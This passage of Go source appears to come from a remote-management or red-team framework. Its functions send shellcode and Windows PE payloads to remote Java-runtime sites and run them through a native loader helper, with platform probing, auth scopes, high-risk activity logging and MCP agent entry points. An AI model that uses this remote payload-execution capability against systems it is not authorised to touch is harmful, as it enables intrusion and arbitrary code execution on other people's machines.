		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "native_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"execution_mode": mode, "declared_os": declOS, "declared_arch": declArch, "declared_bits": declBits, "payload_path": in.PayloadPath, "payload_len": len(payload)}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "shellcode",
		Source:        actorSource(actor, "execute_native_shellcode"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       layerID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: fmt.Sprintf("%s (%s/%s-%s)", mode, declOS, declArch, declBits),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed native shellcode (" + mode + ")", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "crashed": m["crashed"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) ExecuteNativePE(ctx context.Context, actor Actor, siteID string, in JavaNativePEInput) (*JavaExecEnvelope, error) {
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	var peArch string
	var err error
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
		peArch, err = javaexec.DetectPEMachine(payload)
		if err != nil {
			return nil, err
		}
	}
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_pe"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	if !strings.EqualFold(site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("native.loader is only available for java sites (got %q)", site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "deny", uErr.Code, &store.ActivityDetails{Summary: "Native payload execution rejected for non-Java site", AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}
	var allowedRoots []string
	if authScope != nil {
		allowedRoots = authScope.AllowedRoots
	}
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		return nil, err
	}
	tgtOS, _, _ := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != "windows" {
		return nil, &javaexec.Error{Code: "unsupported_platform", Message: fmt.Sprintf("Windows PE execution requires a Windows target JVM (detected: %s)", tgtOS)}
	}
	if peArch == "" && strings.TrimSpace(in.PayloadPath) != "" {
		inspResp, ierr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, map[string]any{
			"action":       []byte("inspect_pe_file"),
			"payload_path": []byte(strings.TrimSpace(in.PayloadPath)),
		}, 15000)
		if ierr != nil {
			return nil, ierr
		}
		im := ntlvStringMap(inspResp.Data)
		if !inspResp.OK || im["ok"] == "0" {
			return nil, &javaexec.Error{
				Code:    firstNonEmpty(inspResp.ErrorCode, im["error_code"], "invalid_payload"),
				Message: firstNonEmpty(inspResp.ErrorMessage, im["error_message"], "failed to inspect remote PE header"),
			}
		}
		peArch = strings.TrimSpace(im["pe_arch"])
	}
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], peArch)
	if herr != nil {
		return nil, &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
	}
	layerArgs := map[string]any{
		"action":        []byte("exec_pe"),
		"timeout_ms":    []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
		"helper_bytes":  helperBin,
		"helper_sha256": []byte(helperSHA),
	}
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if strings.TrimSpace(in.PayloadPath) != "" {
		layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
	} else {
		layerArgs["payload"] = payload
	}
	if strings.TrimSpace(in.ExportName) != "" {
		layerArgs["export_name"] = []byte(strings.TrimSpace(in.ExportName))
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "pe_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"platform_id": platID, "payload_path": in.PayloadPath, "payload_len": len(payload), "export_name": in.ExportName}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "pe",
		Source:        actorSource(actor, "execute_native_pe"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(in.ExportName, in.PayloadPath, platID),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed Windows PE via isolated helper", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func actorSource(actor Actor, mcpName string) string {
	if actor.Type == "mcp" {
		return mcpName
	}
	return "java_exec"
}

func toNTLVMap(in map[string]any) map[string]any {
	out := make(map[string]any, len(in))
	for k, v := range in {
		switch val := v.(type) {
		case string:
			out[k] = []byte(val)
		case []byte:
			out[k] = val
		case bool:
			out[k] = val
		case int:
			out[k] = int32(val)
		case int64:
			out[k] = val
		case float64:
			out[k] = []byte(strconv.FormatFloat(val, 'g', -1, 64))
		case map[string]any:
			out[k] = toNTLVMap(val)
		case []any:
			arr := make([]any, len(val))
			for i, item := range val {
				if m, ok := item.(map[string]any); ok {
					arr[i] = toNTLVMap(m)
				} else {
					arr[i] = []byte(fmt.Sprint(item))
				}
			}
			out[k] = arr
		case nil:
		default:
			out[k] = []byte(fmt.Sprint(val))
		}
	}
	return out
}
